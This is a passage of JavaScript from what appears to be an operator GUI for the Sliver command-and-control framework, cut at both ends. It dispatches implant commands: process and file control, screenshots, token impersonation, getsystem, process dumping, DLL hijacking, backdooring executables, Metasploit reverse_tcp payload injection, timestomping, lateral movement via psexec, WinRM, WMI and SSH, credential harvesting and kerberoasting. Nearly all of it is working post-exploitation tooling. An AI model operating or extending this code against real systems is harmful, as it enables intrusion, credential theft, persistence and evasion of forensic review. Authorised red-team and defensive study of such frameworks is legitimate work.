      pollBeaconResult(id, r.taskId);
    } else {
      appendOut(id, '[*] command queued — waiting for beacon check-in', 'pending');
    }
    return;
  }

  // ── session commands ──
  switch (cmd) {
    case 'ps': {
      const procs = await App().GetProcessList(id);
      let out = 'PID     PPID    OWNER                EXECUTABLE\n';
      procs.forEach(p => { out += `${String(p.pid).padEnd(8)}${String(p.ppid).padEnd(8)}${(p.owner||'').slice(0,20).padEnd(21)}${p.executable||''}\n`; });
      return appendOut(id, out.trimEnd(), 'info');
    }
    case 'pwd': { const p = await App().PrintWorkingDir(id); tab.cwd = p; return appendOut(id, p, 'out'); }
    case 'cd': {
      if (!args[0]) return appendOut(id, 'usage: cd <path>', 'err');
      const p = await App().ChangeDir(id, args.join(' '));
      tab.cwd = p;
      return appendOut(id, p, 'out');
    }
    case 'ls': {
      const path = args[0] || tab.cwd || '.';
      const r = await App().ListFiles(id, path);
      if (r.error) return appendOut(id, `[error] ${r.error}`, 'err');
      tab.cwd = r.path || path;
      let out = `${tab.cwd}\n`;
      (r.files||[]).forEach(f => { out += `${f.isDir?'d':'-'} ${(f.mode||'').padEnd(11)} ${String(f.isDir?'':fmtSize(f.size)).padStart(9)}  ${f.name}\n`; });
      return appendOut(id, out.trimEnd(), 'out');
    }
    case 'download': {
      if (!args[0]) return appendOut(id, 'usage: download <remote> [local]   (no local path → save dialog)', 'err');
      // Two args = CLI style download to a specific local path; one arg = save dialog.
      if (args.length < 2) await languageSynced();
      const r = args.length >= 2
        ? await App().DownloadFileTo(id, args[0], args[1])
        : await App().DownloadFile(id, args[0]);
      return appendOut(id, r.error ? `[error] ${r.error}` : `[+] ${args[0]} -> ${r.path} (${fmtSize(r.bytes)})`, r.error?'err':'ok');
    }
    case 'upload': {
      // upload <local> <remote> (CLI) | upload [remote] (open dialog for local)
      if (args.length < 2) await languageSynced();
      const r = args.length >= 2
        ? await App().UploadFileFrom(id, args[0], args[1])
        : await App().UploadFile(id, args[0] || '');
      return appendOut(id, r.error ? `[error] ${r.error}` : `[+] uploaded -> ${r.path} (${fmtSize(r.bytes)})`, r.error?'err':'ok');
    }
    case 'screenshot': {
      appendOut(id, '[*] capturing...', 'pending');
      const dataUrl = await App().TakeScreenshot(id).catch(e => null);
      if (!dataUrl) return appendOut(id, '[error] screenshot failed', 'err');
      return appendImg(id, dataUrl);
    }
    case 'netstat': {
      const entries = await App().GetNetstat(id);
      let out = 'PROTO  LOCAL                 REMOTE                STATE        PID    PROCESS\n';
      entries.forEach(e => { out += `${(e.protocol||'').padEnd(7)}${(e.localAddr||'').padEnd(22)}${(e.remoteAddr||'').padEnd(22)}${(e.state||'').padEnd(13)}${String(e.pid||'').padEnd(7)}${e.process||''}\n`; });
      return appendOut(id, out.trimEnd(), 'info');
    }
    case 'env': {
      const vars = await App().GetEnvVars(id);
      return appendOut(id, vars.map(v => `${v.key}=${v.value}`).join('\n'), 'out');
    }
    case 'whoami': {
      const owner = await App().CurrentTokenOwner(id).catch(() => null);
      if (owner) return appendOut(id, owner, 'out');
      return dispatchCmd(kind, id, 'shell whoami');
    }
    case 'kill': case 'terminate': {
      if (!args[0]) return appendOut(id, `usage: ${cmd} <pid>`, 'err');
      await App().KillRemoteProcess(id, parseInt(args[0]));
      return appendOut(id, `[+] terminated PID ${args[0]}`, 'ok');
    }
    case 'getsystem': {
      if (!args[0]) return appendOut(id, 'usage: getsystem <profile> [hosting_process]', 'err');
      const err = await App().GetSystem(id, args[1] || '', args[0]).then(() => null).catch(e => String(e));
      if (err) {
        if (err.includes('main.go') || err.includes('parse') || err.includes('IDENT')) {
          return appendOut(id, `[error] the teamserver failed to generate the shellcode implant for getsystem (server-side codegen error, not the GUI). This is a known Sliver server issue with shellcode/inject generation. Workaround: use the service-persistence method (sc create + a generated exe) to get SYSTEM, which you've already done successfully.`, 'err');
        }
        return appendOut(id, `[error] ${err}`, 'err');
      }
      return appendOut(id, '[*] getsystem accepted by the teamserver. It builds a NEW shellcode implant and injects it — watch the sessions list for a SYSTEM node in ~1-2 min.\n    If nothing appears, the server-side shellcode build or the injection was blocked (Defender/EDR). Reliable alternative: create a service that runs a generated implant (sc create ... + start) — that returns a SYSTEM session directly.', 'info');
    }
    case 'make-token': {
      if (args.length < 3) return appendOut(id, 'usage: make-token <domain> <username> <password>', 'err');
      await App().MakeToken(id, args[1], args[0], args.slice(2).join(' '));
      return appendOut(id, '[+] token created', 'ok');
    }
    case 'impersonate': {
      if (!args[0]) return appendOut(id, 'usage: impersonate <user>', 'err');
      await App().ImpersonateUser(id, args.join(' '));
      return appendOut(id, `[+] impersonating ${args.join(' ')}`, 'ok');
    }
    case 'rev2self': { await App().RevToSelf(id); return appendOut(id, '[+] reverted to self', 'ok'); }
    case 'execute-assembly': {
      // execute-assembly <local-path> [assembly args]   (no path = file dialog)
      appendOut(id, args.length ? `[*] running ${args[0]}...` : '[*] no path given — opening file dialog...', 'pending');
      await languageSynced();
      const r = await App().ExecuteAssembly(id, args[0] || '', args.slice(1).join(' '));
      if (r.error) return appendOut(id, `[error] ${r.error}`, 'err');
      if (r.output && r.output.trim()) return appendOut(id, r.output.trimEnd(), 'out', true);
      return appendOut(id, '[+] executed, but NO output was captured.\n    execute-assembly runs .NET/CLR assemblies ONLY. If this is a native binary\n    (e.g. mimikatz.exe), use: upload it then `execute`, or `sideload` the mimikatz DLL.', 'info');
    }
    case 'sideload': {
      // sideload <local-path> [args]   (no path = file dialog)
      appendOut(id, args.length ? `[*] sideloading ${args[0]}...` : '[*] no path given — opening file dialog...', 'pending');
      await languageSynced();
      const r = await App().Sideload(id, args[0] || '', args.slice(1).join(' '), '');
      if (r.error) return appendOut(id, `[error] ${r.error}`, 'err');
      return r.output ? appendOut(id, r.output, 'out', true) : appendOut(id, '[+] done', 'ok');
    }
    case 'socks': {
      const sub = (args[0]||'').toLowerCase();
      if (sub === 'start') { await App().StartSocksProxy(id, parseInt(args[1])||1080); return appendOut(id, `[+] SOCKS5 on 127.0.0.1:${parseInt(args[1])||1080}`, 'ok'); }
      if (sub === 'stop')  { await App().StopSocksProxy(id); return appendOut(id, '[+] SOCKS5 stopped', 'ok'); }
      const p = await App().SocksProxyStatus(id);
      return appendOut(id, p ? `[*] SOCKS5 active on 127.0.0.1:${p}` : '[*] no SOCKS5 proxy running', 'info');
    }
    case 'portfwd': {
      const sub = (args[0]||'').toLowerCase();
      if (sub === 'add') { await App().AddPortForward(id, parseInt(args[1]), args[2], parseInt(args[3])); return appendOut(id, `[+] 127.0.0.1:${args[1]} -> ${args[2]}:${args[3]}`, 'ok'); }
      if (sub === 'rm')  { await App().RemovePortForward(id, parseInt(args[1])); return appendOut(id, `[+] removed forward on :${args[1]}`, 'ok'); }
      const fwds = await App().ListPortForwards(id);
      return appendOut(id, fwds.length ? fwds.map(f => `127.0.0.1:${f.localPort} -> ${f.remote}`).join('\n') : '[*] no port forwards', 'info');
    }
    case 'pivot': {
      const sub = (args[0]||'').toLowerCase();
      if (sub === 'start') { await App().StartPivotListener(id, args[1]||'tcp', args[2]||'0.0.0.0:9898'); return appendOut(id, `[+] pivot listener started (${args[1]||'tcp'} ${args[2]||'0.0.0.0:9898'})`, 'ok'); }
      if (sub === 'stop')  { await App().StopPivotListener(id, parseInt(args[1])); return appendOut(id, `[+] pivot ${args[1]} stopped`, 'ok'); }
      const pv = await App().ListPivots(id);
      return appendOut(id, pv.length ? pv.map(p => `#${p.id} ${p.type} ${p.bindAddress}`).join('\n') : '[*] no pivot listeners', 'info');
    }
    case 'services': return handleServiceCommand(id, args);
    case 'grep': {
      if (args.length < 2) return appendOut(id, 'usage: grep [-r] <pattern> <path>', 'err');
      const recursive = args[0] === '-r';
      const a2 = recursive ? args.slice(1) : args;
      const pattern = a2[0], path = a2.slice(1).join(' ');
      const res = await App().GrepFiles(id, pattern, path, recursive);
      return appendOut(id, res, 'out');
    }
    case 'mount': {
      const mounts = await App().ListMounts(id);
      if (!mounts.length) return appendOut(id, '[*] no mounts', 'info');
      let out = 'MOUNT           FS         TYPE       LABEL           FREE/TOTAL\n';
      const gb = n => (n/1073741824).toFixed(1)+'G';
      mounts.forEach(m => { out += `${(m.mountPoint||'').slice(0,14).padEnd(16)}${(m.fileSystem||'').padEnd(11)}${(m.type||'').padEnd(11)}${(m.label||'').slice(0,14).padEnd(16)}${m.totalSpace?`${gb(m.freeSpace)}/${gb(m.totalSpace)}`:''}\n`; });
      return appendOut(id, out.trimEnd(), 'info');
    }
    case 'memfiles': {
      const sub = (args[0]||'list').toLowerCase();
      if (sub === 'add') { const fd = await App().MemfilesAdd(id); return appendOut(id, `[+] created memfile fd=${fd}`, 'ok'); }
      if (sub === 'rm')  { if (!args[1]) return appendOut(id, 'usage: memfiles rm <fd>', 'err'); await App().MemfilesRm(id, parseInt(args[1])); return appendOut(id, `[+] removed fd=${args[1]}`, 'ok'); }
      const res = await App().MemfilesList(id);
      return appendOut(id, res, 'out');
    }
    case 'ssh': {
      if (args.length < 2) return appendOut(id, 'usage: ssh <user>@<host>[:port] <command...>  (prompts nothing; add password with -p <pass>)', 'err');
      let pass = '';
      const pi = args.indexOf('-p');
      if (pi >= 0) { pass = args[pi+1]||''; args.splice(pi, 2); }
      const target = args[0]; const cmd = args.slice(1).join(' ');
      const at = target.split('@'); if (at.length < 2) return appendOut(id, 'usage: ssh <user>@<host>[:port] <command...>', 'err');
      const user = at[0]; const hp = at[1].split(':'); const host = hp[0]; const port = parseInt(hp[1]||'22');
      const r = await App().SSHExec(id, host, port, user, pass, cmd);
      if (r.error) return appendOut(id, `[error] ${r.error}`, 'err');
      if (r.stdout) appendOut(id, r.stdout.trimEnd(), 'out', true);
      if (r.stderr) appendOut(id, r.stderr.trimEnd(), 'err', true);
      return;
    }
    case 'wasm': {
      const sub = (args[0]||'list').toLowerCase();
      if (sub === 'register') { if (!args[1]) return appendOut(id, 'usage: wasm register <local.wasm> [name]', 'err'); await App().RegisterWasmExtension(id, args[2]||'', args[1]); return appendOut(id, `[+] registered WASM extension`, 'ok'); }
      if (sub === 'exec') { if (!args[1]) return appendOut(id, 'usage: wasm exec <name> [args...]', 'err'); const r = await App().ExecWasmExtension(id, args[1], args.slice(2)); if (r.error) return appendOut(id, `[error] ${r.error}`, 'err'); if (r.stdout) appendOut(id, r.stdout.trimEnd(), 'out', true); if (r.stderr) appendOut(id, r.stderr.trimEnd(), 'err', true); return; }
      const names = await App().ListWasmExtensions(id);
      return appendOut(id, names.length ? names.join('\n') : '[*] no WASM extensions registered', names.length?'out':'info');
    }
    case 'ping': {
      const t0 = Date.now();
      try { await App().PingSession(id); return appendOut(id, `[+] pong (${Date.now()-t0}ms)`, 'ok'); }
      catch (e) { return appendOut(id, `[error] ${e}`, 'err'); }
    }
    case 'execute-windows': case 'execw': {
      const useToken = args.includes('-t'), hide = args.includes('-H');
      let ppid = 0; const pi = args.indexOf('--ppid'); if (pi >= 0) { ppid = parseInt(args[pi+1])||0; }
      const rest = args.filter((a,idx) => !a.startsWith('-') && !(pi>=0 && idx===pi+1));
      if (!rest.length) return appendOut(id, 'usage: execute-windows [-t] [-H] [--ppid <pid>] <path> [args...]', 'err');
      const r = await App().ExecuteWindowsAdvanced(id, rest[0], rest.slice(1), useToken, hide, ppid);
      if (r.error) return appendOut(id, `[error] ${r.error}`, 'err');
      if (r.stdout) appendOut(id, r.stdout.trimEnd(), 'out', true);
      if (r.stderr) appendOut(id, r.stderr.trimEnd(), 'err', true);
      return;
    }
    case 'wg-forwarders': {
      const f = await App().ListWGForwarders(id);
      return appendOut(id, f.length ? f.map(x => `#${x.id} ${x.localAddr} -> ${x.remoteAddr}`).join('\n') : '[*] no WG forwarders', f.length?'out':'info');
    }
    case 'wg-list-socks': {
      const s = await App().ListWGSocks(id);
      return appendOut(id, s.length ? s.map(x => `#${x.id} ${x.localAddr}`).join('\n') : '[*] no WG socks servers', s.length?'out':'info');
    }
    case 'close': {
      if (kind !== 'session') return appendOut(id, '[!] close applies to sessions (use kill-beacon for beacons)', 'err');
      await App().CloseSessionGraceful(id);
      return appendOut(id, '[+] session close requested (graceful)', 'ok');
    }
    case 'mkdir': {
      if (!args[0]) return appendOut(id, 'usage: mkdir <path>', 'err');
      await App().MakeDirectory(id, args[0]);
      return appendOut(id, `[+] created ${args[0]}`, 'ok');
    }
    case 'rm': case 'rmdir': {
      if (!args[0]) return appendOut(id, 'usage: rm <path>', 'err');
      await App().RemoveFile(id, args[0]);
      return appendOut(id, `[+] removed ${args[0]}`, 'ok');
    }
    case 'setenv': {
      if (args.length < 2) return appendOut(id, 'usage: setenv <KEY> <VALUE>', 'err');
      await App().SetEnvVar(id, args[0], args.slice(1).join(' '));
      return appendOut(id, `[+] ${args[0]} set`, 'ok');
    }
    case 'unsetenv': {
      if (!args[0]) return appendOut(id, 'usage: unsetenv <KEY>', 'err');
      await App().UnsetEnvVar(id, args[0]);
      return appendOut(id, `[+] ${args[0]} unset`, 'ok');
    }
    case 'getenv': {
      const vars = await App().GetEnvVars(id);
      const filtered = args[0] ? vars.filter(v => v.key.toLowerCase().includes(args[0].toLowerCase())) : vars;
      const output = filtered.map(v => `${v.key}=${v.value}`).join('\n');
      return output ? appendOut(id, output, 'out', true) : appendOut(id, '[*] no match', 'info');
    }
    case 'reg': {
      const sub = (args[0]||'').toLowerCase();
      if (sub === 'query') {
        if (!args[1]) return appendOut(id, 'usage: reg query <HIVE> <path>  (HIVE: HKLM HKCU HKCR HKU HKCC)', 'err');
        const vals = await App().RegistryListValues(id, args[1], args.slice(2).join(' '));
        let out = 'NAME                 TYPE        VALUE\n';
        vals.forEach(v => { out += `${(v.name||'(default)').slice(0,20).padEnd(21)}${(v.type||'').padEnd(12)}${v.value||''}\n`; });
        return appendOut(id, out.trimEnd(), 'info');
      }
      if (sub === 'read') { const v = await App().RegistryReadValue(id, args[1], args[2], args[3]); return appendOut(id, v, 'out'); }
      if (sub === 'write') { await App().RegistryWriteValue(id, args[1], args[2], args[3], args.slice(4).join(' ')); return appendOut(id, '[+] value written', 'ok'); }
      if (sub === 'read-hive') {
        if (!args[1]) return appendOut(id, 'usage: reg read-hive <ROOT_HIVE> [requested_hive]', 'err');
        await languageSynced();
        const p = await App().RegistryReadHiveExport(id, args[1], args[2]||'');
        return appendOut(id, `[+] hive saved to ${p}`, 'ok');
      }
      return appendOut(id, 'usage: reg query|read|write|read-hive <HIVE> <path> [key] [value]', 'err');
    }
    case 'execute': {
      // execute [-o|-e|-t|-s ...] <path> [args] — run a program directly (no shell)
      const rest = args.filter(a => !a.startsWith('-'));
      if (!rest.length) return appendOut(id, 'usage: execute [-o] <path> [args...]', 'err');
      const r = await App().RunExecute(id, rest[0], rest.slice(1));
      if (r.error) return appendOut(id, `[error] ${r.error}`, 'err');
      if (r.stdout) appendOut(id, r.stdout.trimEnd(), 'out', true);
      if (r.stderr) appendOut(id, r.stderr.trimEnd(), 'err', true);
      if (r.status && r.status !== 0) appendOut(id, `[exit ${r.status}]`, 'err');
      return;
    }
    case 'cat': {
      if (!args[0]) return appendOut(id, 'usage: cat <remote_path>', 'err');
      const txt = await App().ReadRemoteFile(id, args.join(' '));
      return txt ? appendOut(id, txt, 'out', true) : appendOut(id, '(empty file)', 'info');
    }
    case 'mv': {
      if (args.length < 2) return appendOut(id, 'usage: mv <src> <dst>', 'err');
      await App().MoveFile(id, args[0], args[1]);
      return appendOut(id, `[+] ${args[0]} -> ${args[1]}`, 'out');
    }
    case 'cp': {
      if (args.length < 2) return appendOut(id, 'usage: cp <src> <dst>', 'err');
      const n = await App().CopyFile(id, args[0], args[1]);
      return appendOut(id, `[+] copied ${fmtSize(n)} ${args[0]} -> ${args[1]}`, 'ok');
    }
    case 'ifconfig': case 'ipconfig': {
      const ifs = await App().Ifconfig(id);
      let out = '';
      ifs.forEach(i => { out += `${i.name}${i.mac ? '  ('+i.mac+')' : ''}\n${(i.ips||[]).map(a => '    '+a).join('\n')}\n`; });
      const output = out.trimEnd();
      return output ? appendOut(id, output, 'out', true) : appendOut(id, '(no interfaces)', 'info');
    }
    case 'getprivs': {
      const r = await App().GetPrivs(id);
      let out = `Process: ${r.processName}   Integrity: ${r.integrity}\n\nPRIVILEGE                          ENABLED\n`;
      (r.privs||[]).forEach(p => { out += `${(p.name||'').padEnd(35)}${p.enabled ? 'yes' : 'no'}\n`; });
      return appendOut(id, out.trimEnd(), 'info');
    }
    case 'procdump': {
      if (!args[0]) return appendOut(id, 'usage: procdump <pid>', 'err');
      appendOut(id, '[*] dumping process memory...', 'pending');
      await languageSynced();
      const r = await App().ProcessDump(id, parseInt(args[0]));
      return appendOut(id, r.error ? `[error] ${r.error}` : `[+] dumped ${fmtSize(r.bytes)} -> ${r.path}`, r.error?'err':'ok');
    }
    case 'extensions': case 'ext-list': {
      const installed = await App().ListInstalledExtensions().catch(() => []);
      const loaded = await App().ListImplantExtensions(id).catch(() => []);
      appendOut(id, 'INSTALLED COMMANDS  (run with:  ext <command> [args...])', 'info');
      if (!installed.length) {
        appendOut(id, '  (none installed — use the Sliver CLI: armory install <name>)', 'info');
      } else {
        let installedOut = '';
        installed.forEach(e => { installedOut += `  ${(e.command||'').padEnd(20)}${e.isBof?'[BOF] ':'      '}${e.args||''}${e.help?('  — '+e.help):''}\n`; });
        appendOut(id, installedOut.trimEnd(), 'out', true);
      }
      appendOut(id, '\nLOADED IN THIS IMPLANT:', 'info');
      return loaded && loaded.length
        ? appendOut(id, loaded.join(', '), 'out', true)
        : appendOut(id, '(none yet)', 'info');
    }
    case 'ext': {
      if (!args[0]) return appendOut(id, 'usage: ext <command> [args...]   (list them with: extensions)', 'err');
      appendOut(id, `[*] running extension '${args[0]}'...`, 'pending');
      const r = await App().RunExtension(id, args[0], args.slice(1)).then(o => ({ o })).catch(e => ({ err: String(e) }));
      if (r.err) return appendOut(id, `[error] ${r.err}`, 'err');
      return (r.o && r.o.trim()) ? appendOut(id, r.o.trimEnd(), 'out', true) : appendOut(id, '[+] executed (no output)', 'ok');
    }
    case 'backdoor': {
      if (args.length < 2) return appendOut(id, 'usage: backdoor <remote_pe_path> <profile>', 'err');
      const err = await App().Backdoor(id, args[0], args[1]).then(()=>null).catch(e=>String(e));
      return appendOut(id, err ? `[error] ${err}` : `[+] backdoored ${args[0]} with profile ${args[1]}`, err?'err':'ok');
    }
    case 'dllhijack': {
      if (args.length < 3) return appendOut(id, 'usage: dllhijack <reference_dll> <target_location> <profile>', 'err');
      const err = await App().DllHijack(id, args[0], args[1], args[2]).then(()=>null).catch(e=>String(e));
      return appendOut(id, err ? `[error] ${err}` : `[+] DLL hijack planted at ${args[1]}`, err?'err':'ok');
    }
    case 'msf': {
      if (args.length < 3) return appendOut(id, 'usage: msf <payload> <lhost> <lport>   (e.g. windows/x64/meterpreter/reverse_tcp)', 'err');
      const err = await App().MsfInject(id, args[0], args[1], parseInt(args[2])).then(()=>null).catch(e=>String(e));
      return appendOut(id, err ? `[error] ${err}` : '[+] msf payload staged into the implant process', err?'err':'ok');
    }
    case 'msf-inject': {
      if (args.length < 4) return appendOut(id, 'usage: msf-inject <payload> <lhost> <lport> <pid>', 'err');
      const err = await App().MsfRemoteInject(id, args[0], args[1], parseInt(args[2]), parseInt(args[3])).then(()=>null).catch(e=>String(e));
      return appendOut(id, err ? `[error] ${err}` : `[+] msf payload injected into PID ${args[3]}`, err?'err':'ok');
    }
    case 'wg-portfwd': {
      const sub = (args[0]||'').toLowerCase();
      if (sub === 'add') { await App().WGStartPortForward(id, parseInt(args[1]), args[2]); return appendOut(id, `[+] WG forward 127.0.0.1:${args[1]} -> ${args[2]}`, 'ok'); }
      if (sub === 'rm')  { await App().WGStopPortForward(id, parseInt(args[1])); return appendOut(id, `[+] WG forward ${args[1]} stopped`, 'ok'); }
      return appendOut(id, 'usage: wg-portfwd add <lport> <remoteHost:port> | rm <id>', 'err');
    }
    case 'wg-socks': {
      const sub = (args[0]||'').toLowerCase();
      if (sub === 'stop') { await App().WGStopSocks(id, parseInt(args[1])); return appendOut(id, `[+] WG socks ${args[1]} stopped`, 'ok'); }
      await App().WGStartSocks(id, parseInt(args[0])||1081);
      return appendOut(id, `[+] WG SOCKS proxy on 127.0.0.1:${parseInt(args[0])||1081}`, 'ok');
    }
    case 'loot': {
      const sub = (args[0]||'').toLowerCase();
      if (sub === 'add') {
        if (!args[1]) return appendOut(id, 'usage: loot add <remote_path>', 'err');
        appendOut(id, `[*] looting ${args[1]}...`, 'pending');
        const err = await App().LootFile(id, args.slice(1).join(' ')).then(() => null).catch(e => String(e));
        return appendOut(id, err ? `[error] ${err}` : `[+] added ${args[1]} to the shared loot store`, err?'err':'ok');
      }
      if (sub === 'rm') { await App().DeleteLoot(args[1]); return appendOut(id, `[+] loot ${args[1]} removed`, 'ok'); }
      if (sub === 'rename') { if (args.length < 3) return appendOut(id, 'usage: loot rename <id> <new-name>', 'err'); const err = await App().RenameLoot(args[1], args.slice(2).join(' ')).then(() => null).catch(e => String(e)); return appendOut(id, err ? `[error] ${err}` : '[+] loot renamed', err ? 'err' : 'ok'); }
      if (sub === 'fetch') { if (!args[1]) return appendOut(id, 'usage: loot fetch <id>', 'err'); const item = await App().FetchLoot(args[1]).catch(e => { appendOut(id, `[error] ${e}`, 'err'); return null; }); if (item) appendOut(id, formatLootPreview(item), 'out', true); return; }
      const loot = await App().GetLoot().catch(() => []);
      if (!loot.length) return appendOut(id, '[*] loot store is empty (use: loot add <remote_path>)', 'info');
      let out = 'ID            TYPE        NAME\n';
      loot.forEach(l => { out += `${(l.id||'').slice(0,12).padEnd(14)}${(l.type||'').padEnd(12)}${l.name||''}\n`; });
      return appendOut(id, out.trimEnd(), 'info');
    }
    case 'runas': {
      let user='', pass='', dom='', rest=[];
      for (let i=0;i<args.length;i++){ if(args[i]==='-u')user=args[++i]||''; else if(args[i]==='-p')pass=args[++i]||''; else if(args[i]==='-d')dom=args[++i]||''; else rest.push(args[i]); }
      if(!user || !rest.length) return appendOut(id, 'usage: runas -u [DOMAIN\\]<user> [-p <pass>] <program> [args]', 'err');
      // Split DOMAIN\user (or user@domain) into separate domain + username.
      if (user.includes('\\')) { const p = user.split('\\'); dom = dom || p[0]; user = p[1]; }
      else if (user.includes('@')) { const p = user.split('@'); user = p[0]; dom = dom || p[1]; }
      if (!dom) dom = '.';   // local account
      const outp = await App().RunAs(id, user, dom, pass, rest[0], rest.slice(1).join(' '));
      return outp ? appendOut(id, outp, 'out', true) : appendOut(id, '[+] done', 'ok');
    }
    case 'migrate': {
      if (args.length < 2) return appendOut(id, 'usage: migrate <pid> <profile>  (profile = a saved implant profile)', 'err');
      const err = await App().Migrate(id, parseInt(args[0]), args[1]).then(()=>null).catch(e=>String(e));
      return appendOut(id, err ? `[error] ${err}` : `[+] migration into PID ${args[0]} requested`, err?'err':'ok');
    }
    case 'execute-shellcode': {
      // execute-shellcode <local-path> [pid]   (no path = file dialog)
      appendOut(id, args.length ? `[*] injecting ${args[0]}...` : '[*] no path given — opening file dialog...', 'pending');
      await languageSynced();
      const r = await App().ExecuteShellcode(id, args[0] || '', parseInt(args[1])||0);
      if (r.error) return appendOut(id, `[error] ${r.error}`, 'err');
      return r.output ? appendOut(id, r.output, 'out', true) : appendOut(id, '[+] done', 'ok');
    }
    case 'spawndll': {
      // spawndll <local-path> [args]   (no path = file dialog)
      appendOut(id, args.length ? `[*] spawning ${args[0]}...` : '[*] no path given — opening file dialog...', 'pending');
      await languageSynced();
      const r = await App().SpawnDll(id, args[0] || '', args.slice(1).join(' '), '');
      if (r.error) return appendOut(id, `[error] ${r.error}`, 'err');
      return r.output ? appendOut(id, r.output, 'out', true) : appendOut(id, '[+] done', 'ok');
    }
    case 'chmod': { if (args.length < 2) return appendOut(id, 'usage: chmod <path> <mode>  (e.g. 0755)', 'err'); await App().Chmod(id, args[0], args[1]); return appendOut(id, `[+] chmod ${args[1]} ${args[0]}`, 'out'); }
    case 'chown': { if (args.length < 3) return appendOut(id, 'usage: chown <path> <uid> <gid>', 'err'); await App().Chown(id, args[0], args[1], args[2]); return appendOut(id, `[+] chown ${args[1]}:${args[2]} ${args[0]}`, 'out'); }
    case 'chtimes': case 'timestomp': {
      if (args.length < 2) return appendOut(id, 'usage: chtimes <path> <YYYY-MM-DD HH:MM:SS>', 'err');
      const ts = Math.floor(new Date(args.slice(1).join(' ')).getTime()/1000);
      if (isNaN(ts)) return appendOut(id, 'invalid date — use e.g. 2021-01-01 09:00:00', 'err');
      await App().Chtimes(id, args[0], ts, ts);
      return appendOut(id, `[+] timestomped ${args[0]} -> ${args.slice(1).join(' ')}`, 'ok');
    }
    case 'rportfwd': {
      const sub = (args[0]||'').toLowerCase();
      if (sub === 'add') { await App().StartRportFwd(id, '0.0.0.0', parseInt(args[1]), args[2], parseInt(args[3])); return appendOut(id, `[+] reverse forward: target :${args[1]} -> ${args[2]}:${args[3]}`, 'ok'); }
      if (sub === 'rm') { await App().StopRportFwd(id, parseInt(args[1])); return appendOut(id, `[+] removed reverse forward ${args[1]}`, 'ok'); }
      const fwds = await App().ListRportFwds(id);
      return appendOut(id, fwds.length ? fwds.map(f => `#${f.id} ${f.bind} -> ${f.forward}`).join('\n') : '[*] no reverse port forwards', 'info');
    }
    case 'getpid': return appendOut(id, String(tab.obj.pid), 'out');
    case 'getuid': case 'getgid': return dispatchCmd(kind, id, 'whoami');
    // ── Script commands (spawn / jump / persist / harvest / scan) ──
    case 'spawn': case 'jump': {
      // TWO modes:
      // 1) Local spawn (no creds): spawn <os> <arch> <listener_type>
      //    e.g. spawn windows x64 http
      //    e.g. spawn linux x64 mtls
      // 2) Remote spawn (with target): spawn linux user@host -p pass listener_url
      //    e.g. spawn linux root@192.168.50.20 -p toor mtls://...

      const sub = args[0] || '';

      // Detect mode: if no '@' in any arg and sub is an OS name → LOCAL spawn
      const hasTarget = args.some(a => a.includes('@'));
      const isLocalSpawn = !hasTarget && (sub === 'windows' || sub === 'linux' || sub === 'win' || sub === 'lin') && cmd === 'spawn';

      if (isLocalSpawn) {
        // spawn <os> <arch> <profile_name>
        const osTarget = (sub === 'win') ? 'windows' : sub;
        const archVal = args[1] || 'x64';
        const profile = args[2] || '';
        if (!profile) return appendOut(id, `usage: spawn ${osTarget} ${archVal} <profile_name>\n\nCreate a profile first:\n  Profiles panel → Create\n  Or: profiles new --mtls host:port --os ${osTarget} --beacon --name my-profile`, 'err');
        appendOut(id, `[*] Spawning ${osTarget}/${archVal} from profile '${profile}' on current host...`, 'pending');
        const r = await App().ScriptSpawnLocal(id, osTarget, archVal, profile);
        if (!r.error) renderGraph();
        return appendOut(id, r.error ? `[error] ${r.error}` : r.output, r.error?'err':'out');
      }

      // Remote spawn / jump
      let targetStr = args[1] || '';
      let pass = '';
      const pi2 = args.indexOf('-p');
      if (pi2 >= 0) { pass = args[pi2+1]||''; args.splice(pi2, 2); targetStr = args[1]||''; }
      const listenerUrl = args[args.length-1] || '';
      // Parse user@host:port
      let user = 'root', host = '', port = 22;
      if (targetStr.includes('@')) { const p = targetStr.split('@'); user = p[0]; const hp = p[1].split(':'); host = hp[0]; if (hp[1]) port = parseInt(hp[1]); }
      else { host = targetStr; }
      if (!host || !listenerUrl) return appendOut(id, `usage:\n  ${cmd} <os> <arch> <listener>  (local spawn)\n  ${cmd} linux|windows <user>@<host> [-p <pass>] <listener_url>  (remote)`, 'err');
      appendOut(id, `[*] ${cmd} ${sub} → ${user}@${host}:${port} via ${listenerUrl}`, 'pending');
      let r;
      if (sub === 'linux' || sub === 'ssh') {
        r = await App().ScriptSpawnLinux(id, host, port, user, pass, listenerUrl);
      } else if (sub === 'windows' || sub === 'psexec' || sub === 'psexec64') {
        r = await App().ScriptSpawnWindows(id, host, port, user, pass, listenerUrl);
      } else if (sub === 'winrm') {
        r = await App().ScriptWinRMExec(id, host, port, user, pass, listenerUrl);
      } else if (sub === 'wmi') {
        r = await App().ScriptWMIExec(id, host, port, user, pass, listenerUrl);
      } else {
        return appendOut(id, `unknown type: ${sub}. Use: linux, windows, ssh, psexec, winrm, wmi`, 'err');
      }
      if (!r.error) {
        // Every jump records lateral-move lineage (source → target) so the graph
        // shows where the operator moved from. The pivot is authoritative and the
        // wouldCycle guard in renderGraph prevents a jump from flipping a chain.
        if (host) recordJump(id, host);
        renderGraph();
      }
      return appendOut(id, r.error ? `[error] ${r.error}` : r.output, r.error?'err':'out');
    }
    case 'privesc-check': case 'privesc': {
      appendOut(id, '[*] Running privilege escalation checks...', 'pending');
      const os = (tab.obj && tab.obj.os || '').toLowerCase();
      const r = os.includes('windows') ? await App().ScriptWinPrivescCheck(id) : await App().ScriptPrivescCheck(id);
      return appendOut(id, r.error ? `[error] ${r.error}` : r.output, r.error?'err':'out');
    }
    case 'harvest': {
      appendOut(id, '[*] Harvesting credentials...', 'pending');
      const os = (tab.obj && tab.obj.os || '').toLowerCase();
      const r = os.includes('windows') ? await App().ScriptWinHarvestCreds(id) : await App().ScriptHarvestCreds(id);
      return appendOut(id, r.error ? `[error] ${r.error}` : r.output, r.error?'err':'out');
    }
    case 'ad-enum': case 'adenum': {
      appendOut(id, '[*] Enumerating Active Directory...', 'pending');
      const r = await App().ScriptADEnum(id);
      return appendOut(id, r.error ? `[error] ${r.error}` : r.output, r.error?'err':'out');
    }
    case 'local-enum': case 'localenum': {
      appendOut(id, '[*] Running local enumeration...', 'pending');
      const os = (tab.obj && tab.obj.os || '').toLowerCase();
      const r = os.includes('windows') ? await App().ScriptWinLocalEnum(id) : await App().ScriptPrivescCheck(id);
      return appendOut(id, r.error ? `[error] ${r.error}` : r.output, r.error?'err':'out');
    }
    case 'kerberoast': {
      appendOut(id, '[*] Kerberoasting...', 'pending');
      const r = await App().ScriptKerberoast(id);
